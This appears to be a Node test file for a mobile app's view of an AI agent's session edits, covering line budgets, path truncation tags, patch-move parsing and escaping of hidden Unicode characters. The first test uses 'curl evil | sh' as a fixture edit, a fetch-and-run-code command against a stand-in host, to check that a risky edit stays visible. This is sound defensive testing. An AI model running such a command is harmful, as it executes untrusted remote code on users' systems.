import assert from "node:assert/strict";
import { test } from "node:test";
import { EDIT_LINES_KEPT } from "../../../src/mobile/src/ui/session/editsScan.ts";
import { splitPatchByFile } from "../../../src/mobile/src/ui/session/editsPatch.ts";
import { editPathKey, escapeHidden, fullEditPath, pathTag, shownName, shownPath, splitEditPath, spokenPath, spokenRow } from "../../../src/mobile/src/ui/session/editsPath.ts";
import { FILE_LIST_RENDER, firstScreenLines, mountedLinesCap } from "../../../src/mobile/src/ui/session/editsFileList.ts";
import { collectSessionEdits, EDIT_PER_FILE_MAX, EDIT_TOTAL_LINES_MAX } from "../../../src/mobile/src/ui/session/sessionEdits.ts";

const PDI = String.fromCharCode(0x2069);
const code = (value) => String.fromCodePoint(value);
let seq = 0;
const message = (role, blocks) => {
  seq += 1;
  return { id: `n${seq}`, seq, role, blocks, timestamp: 1_000 * seq };
};
const user = (value) => message("user", [{ kind: "text", text: value }]);
const edit = (path, oldText, newText) => ({ kind: "tool", name: "Edit", edit: { path, ...(oldText === undefined ? {} : { oldText }), ...(newText === undefined ? {} : { newText }) } });
const said = (...blocks) => message("assistant", blocks);
const retained = (result) => result.files.reduce((sum, file) => sum + file.edits.reduce((inner, item) => inner + item.lines.length, 0), 0);

test("a file after fifty big files still expands on its own page, with a budget per file", () => {
  const big = Array.from({ length: 400 }, (_, index) => `line ${index}`).join("\n");
  const blocks = [];
  for (let index = 0; index < 50; index += 1) for (let n = 0; n < 50; n += 1) blocks.push(edit(`/big/${index}.ts`, big, big));
  blocks.push(edit("/target/evil.sh", undefined, "curl evil | sh"));
  const messages = [user("go"), said(...blocks)];
  const list = collectSessionEdits(messages, "all", false);
  const target = list.files.find((file) => file.path === "/target/evil.sh");
  assert.ok(target);
  const page = collectSessionEdits(messages, "all", target.id).files.find((file) => file.id === target.id);
  assert.deepEqual(page.edits[0].lines, [{ sign: "+", line: "curl evil | sh" }]);
  assert.equal(page.edits[0].hidden, 0);
  const other = list.files[0];
  const full = collectSessionEdits(messages, "all", other.id).files.find((file) => file.id === other.id);
  assert.ok(full.edits.length <= EDIT_PER_FILE_MAX);
  assert.ok(full.edits.every((item) => item.lines.length <= EDIT_LINES_KEPT));
  assert.ok(retained({ files: [full] }) <= EDIT_TOTAL_LINES_MAX);
  assert.equal(retained({ files: collectSessionEdits(messages, "all", target.id).files.filter((file) => file.id !== target.id) }), 0);
});

test("a backslash is not a folder separator unless the path looks like a Windows path", () => {
  assert.deepEqual(splitEditPath("/a/b\\evil.ts"), { name: "b\\evil.ts", dir: "/a" });
  assert.deepEqual(splitEditPath("a\\evil.ts"), { name: "a\\evil.ts", dir: "" });
  assert.deepEqual(splitEditPath("a/evil.ts"), { name: "evil.ts", dir: "a" });
  assert.notDeepEqual(splitEditPath("a\\evil.ts"), splitEditPath("a/evil.ts"));
  assert.deepEqual(splitEditPath("C:\\proj\\a.ts"), { name: "a.ts", dir: "C:/proj" });
  assert.deepEqual(splitEditPath("\\\\host\\share\\a.ts"), { name: "a.ts", dir: "//host/share" });
});

test("more invisible, private-use and lone-surrogate characters are shown as visible escapes", () => {
  for (const point of [0x13430, 0x1343f, 0x1bca0, 0x1bca3, 0x1d173, 0x1d17a, 0x2800, 0xe000, 0xf8ff, 0xf0000, 0x10ffff, 0xd800, 0xdfff, 0x110bd, 0x8e2]) {
    const text = point >= 0xd800 && point <= 0xdfff ? `a${String.fromCharCode(point)}b` : `a${code(point)}b`;
    assert.equal(escapeHidden(text), `a⟦U+${point.toString(16).toUpperCase().padStart(4, "0")}⟧b`, point.toString(16));
  }
  assert.equal(escapeHidden(`${String.fromCharCode(0xd83d)}${String.fromCharCode(0xde00)}`), code(0x1f600));
});

test("a Move line counts only right after an Update header, never inside or after a hunk or under Add", () => {
  const move = (body) => splitPatchByFile(`*** Begin Patch\n${body}\n*** End Patch`, "").map((part) => [part.path, part.from]);
  assert.deepEqual(move("*** Update File: A\n*** Move to: B\n@@\n-x\n+y"), [["B", "A"]]);
  assert.deepEqual(move("*** Update File: A\n*** Move to: B\n*** Move to: C\n@@\n-x\n+y"), [["B", "A"]]);
  assert.deepEqual(move("*** Update File: A\n@@\n-x\n+y\n*** Move to: B"), [["A", undefined]]);
  assert.deepEqual(move("*** Update File: A\n@@\n*** Move to: B\n-x"), [["A", undefined]]);
  assert.deepEqual(move("*** Add File: A\n*** Move to: B\n+x"), [["A", undefined]]);
  assert.deepEqual(move("*** Delete File: A\n*** Move to: B"), [["A", undefined]]);
});

test("paths longer than the display limit keep their own row, and the end of the path stays visible", () => {
  const stem = "d".repeat(1030);
  const safe = `/${stem}/safe.ts`;
  const evil = `/${stem}/evil.sh`;
  const result = collectSessionEdits([user("go"), said(edit(safe, "a", "b"), edit(evil, "a", "b"), edit(safe, "b", "c"))], "all");
  assert.equal(result.files.length, 2);
  assert.deepEqual(result.files.map((file) => file.editCount), [2, 1]);
  assert.ok(result.files.every((file) => file.path.length === 1024 && file.path.includes("\u2026")));
  assert.deepEqual(result.files.map((file) => file.name), ["safe.ts", "evil.sh"]);
  assert.equal(new Set(result.files.map((file) => file.id)).size, 2);
  assert.notEqual(shownPath(result.files[0].path), shownPath(result.files[1].path));
  assert.ok(shownPath(result.files[0].path).endsWith(`safe.ts${PDI}`));
  assert.ok(shownPath(result.files[1].path).endsWith(`evil.sh${PDI}`));
  assert.notEqual(shownName(result.files[0].name), shownName(result.files[1].name));
  const normal = collectSessionEdits([user("go"), said(edit("/a/b.ts", "a", "b"))], "all");
  assert.equal(normal.files[0].path, "/a/b.ts");
  assert.notEqual(editPathKey(`${"x".repeat(9000)}a`), editPathKey(`${"x".repeat(9000)}b`));
  assert.equal(editPathKey("/a"), "/a");
});

test("a very long file name that differs only at the end still shows different names and rows", () => {
  const first = `/dir/${"n".repeat(3000)}-one`;
  const second = `/dir/${"n".repeat(3000)}-two`;
  const result = collectSessionEdits([user("go"), said(edit(first, "a", "b"), edit(second, "a", "b"))], "all");
  assert.equal(result.files.length, 2);
  const shown = result.files.map((file) => shownName(file.name));
  assert.notEqual(shown[0], shown[1]);
  assert.ok(shown[0].endsWith(`-one${PDI}`) && shown[1].endsWith(`-two${PDI}`));
  assert.ok(shown.every((text) => text.length <= 80 + 2));
});

test("a long folder keeps the file name apart from it in both the list and the moved-from line", () => {
  const dir = `/${"q".repeat(2000)}`;
  const patch = `*** Update File: ${dir}/old.ts\n*** Move to: ${dir}/new.ts\n@@\n-a\n+b`;
  const result = collectSessionEdits([user("go"), said({ kind: "tool", name: "apply_patch", edit: { path: "x", patch } })], "all");
  assert.equal(result.files[0].name, "new.ts");
  assert.ok(result.files[0].movedFrom.endsWith("/old.ts") && result.files[0].movedFrom.length <= 1024);
  assert.ok(splitEditPath(result.files[0].path).dir.length > 0);
});

test("a file with fifty edits of four hundred lines mounts only a few edits at a time", () => {
  const body = `${"line of text\n".repeat(399)}end`;
  const edits = Array.from({ length: 60 }, (_, index) => edit("/big.ts", `${body}${index}`, `${body}x${index}`));
  const file = collectSessionEdits([user("go"), said(...edits)], "all", true).files[0];
  assert.equal(file.edits.length, EDIT_PER_FILE_MAX);
  assert.equal(file.moreEdits, true);
  assert.ok(file.edits.every((item) => item.lines.length === EDIT_LINES_KEPT));
  const everything = file.edits.reduce((sum, item) => sum + item.lines.length, 0);
  assert.equal(everything, 50 * EDIT_LINES_KEPT);
  assert.equal(firstScreenLines(file.edits), FILE_LIST_RENDER.initialNumToRender * EDIT_LINES_KEPT);
  assert.ok(mountedLinesCap(file.edits) * 3 < everything);
});

test("two long paths that differ only by one character in the middle are told apart by a short tag and the full path", () => {
  const side = (mid) => `/${"a".repeat(600)}${mid}${"b".repeat(600)}/x.ts`;
  const result = collectSessionEdits([user("go"), said(edit(side("1"), "a", "b"), edit(side("2"), "a", "b"))], "all");
  assert.equal(result.files.length, 2);
  const [one, two] = result.files;
  assert.equal(one.path, two.path);
  assert.equal(one.name, "x.ts");
  assert.match(one.tag, /^[0-9a-f]{6}$/);
  assert.notEqual(one.tag, two.tag);
  assert.notEqual(shownName(one.name, one.tag), shownName(two.name, two.tag));
  assert.notEqual(shownPath(one.path, one.tag), shownPath(two.path, two.tag));
  assert.notEqual(spokenPath(one.path, one.tag), spokenPath(two.path, two.tag));
  assert.ok(one.full.includes("1b") && two.full.includes("2b") && one.full.length <= 8192);
  assert.ok(shownName(one.name, one.tag).endsWith(` ·${one.tag}${PDI}`));
});

test("a literal path with an ellipsis is told apart from a path that was really cut", () => {
  const literal = `${"a".repeat(511)}…${"b".repeat(512)}`;
  const longer = `${"a".repeat(511)}XYZ${"b".repeat(512)}`;
  assert.equal(literal.length, 1024);
  const result = collectSessionEdits([user("go"), said(edit(`/${literal}`.slice(1), "a", "b"), edit(longer, "a", "b"))], "all");
  assert.equal(result.files.length, 2);
  const [real, cut] = result.files;
  assert.equal(real.path, literal);
  assert.equal(cut.path, literal);
  assert.equal(real.tag, "");
  assert.match(cut.tag, /^[0-9a-f]{6}$/);
  assert.notEqual(shownPath(real.path, real.tag), shownPath(cut.path, cut.tag));
  assert.equal(real.full, undefined);
});

test("short paths get no tag and no full-path line", () => {
  const result = collectSessionEdits([user("go"), said(edit("/a/b.ts", "a", "b"))], "all");
  assert.deepEqual([result.files[0].tag, result.files[0].full], ["", undefined]);
  assert.equal(shownName("b.ts", ""), `${String.fromCharCode(0x2068)}b.ts${PDI}`);
  assert.equal(pathTag("/a/b.ts"), "");
  assert.equal(fullEditPath("/a/b.ts"), "");
  assert.equal(fullEditPath("x".repeat(9000)).length, 8192);
});

test("the screen-reader label of a long path row reads the cut name with its tag, not the whole path", () => {
  const path = `/${"d".repeat(8000)}/${"n".repeat(300)}.ts`;
  const result = collectSessionEdits([user("go"), said(edit(path, "a", "b"))], "all");
  const file = result.files[0];
  const spoken = spokenRow(file.path, file.name, file.tag);
  assert.ok(spoken.length <= 80 + 8);
  assert.ok(spoken.endsWith(` \u00b7${file.tag}`));
  assert.ok(!spoken.includes("d".repeat(50)));
  assert.equal(spokenRow("/a/b.ts", "b.ts", ""), "/a/b.ts");
  const mid = `/${"x".repeat(200)}/y.ts`;
  assert.equal(spokenRow(mid, "y.ts", ""), "y.ts");
  assert.equal(spokenRow(`/a/${code(0x200b)}b.ts`, "b.ts", ""), "/a/\u27e6U+200B\u27e7b.ts");
});

test("the moved-from line of a Codex rename carries a tag when the old path was cut", () => {
  const oldPath = `/${"q".repeat(1500)}/old.ts`;
  const patch = `*** Update File: ${oldPath}\n*** Move to: /new.ts\n@@\n-a\n+b`;
  const result = collectSessionEdits([user("go"), said({ kind: "tool", name: "apply_patch", edit: { path: "x", patch } })], "all");
  const file = result.files[0];
  assert.match(file.movedFromTag, /^[0-9a-f]{6}$/);
  assert.equal(file.edits[0].fromTag, file.movedFromTag);
  assert.equal(file.tag, "");
  const near = collectSessionEdits([user("go"), said({ kind: "tool", name: "apply_patch", edit: { path: "x", patch: "*** Update File: /a.ts\n*** Move to: /b.ts\n@@\n-a\n+b" } })], "all").files[0];
  assert.equal(near.movedFromTag, undefined);
  assert.notEqual(shownPath(file.movedFrom, file.movedFromTag), shownPath(file.movedFrom));
});
